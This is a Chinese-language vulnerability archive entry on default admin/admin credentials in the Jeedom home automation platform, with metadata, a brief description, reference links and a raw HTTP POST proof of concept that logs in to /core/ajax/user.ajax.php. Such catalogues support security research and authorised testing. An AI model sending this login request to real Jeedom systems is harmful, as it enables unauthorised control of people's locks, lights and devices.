---
title: Jeedom /core/ajax/user.ajax.php 默认口令漏洞
cve: ''
severity: 中危
type: 默认口令
vendor: jeedom
product: Jeedom
published: '2026-03-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/Y4JNasqzw7UP-1j5-4AdMuSPd8viZCMJ2K6pMxTHTZPxGc0YB_oIY5eBeiCcjUuCHPiKp5AgYTL9Z9po5YsVQWa0UvZmRNqoRg
references:
- https://s4e.io/tools/jeedom-default-login-scanner
- https://www.synacktiv.com/sites/default/files/2021-10/advisory_Jeedom_Auth_Bypass_CVE-2021-42557.pdf
---

# Jeedom /core/ajax/user.ajax.php 默认口令漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Y4JNasqzw7UP-1j5-4AdMuSPd8viZCMJ2K6pMxTHTZPxGc0YB_oIY5eBeiCcjUuCHPiKp5AgYTL9Z9po5YsVQWa0UvZmRNqoRg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：默认口令
- **影响产品**：Jeedom
- **收录日期**：2026-03-09
- **PoC 状态**：Public

## 描述

Jeedom是一个由开源软件构成的家庭自动化平台，它可以控制灯、锁、多媒体等等。其存在默认管理账户admin/admin。

## PoC

```http
POST /core/ajax/user.ajax.php HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 6.3; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2226.0 Safari/537.36
Connection: close
Content-Length: 75
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Accept-Encoding: gzip

action=login&username=admin&password=admin&twoFactorCode=&storeConnection=0
```

独立文件：[`pocs/2026/2026_jeedom-core-ajax-user-ajax-php-默认口令漏洞.http`](../../pocs/2026/2026_jeedom-core-ajax-user-ajax-php-默认口令漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://s4e.io/tools/jeedom-default-login-scanner
- https://www.synacktiv.com/sites/default/files/2021-10/advisory_Jeedom_Auth_Bypass_CVE-2021-42557.pdf
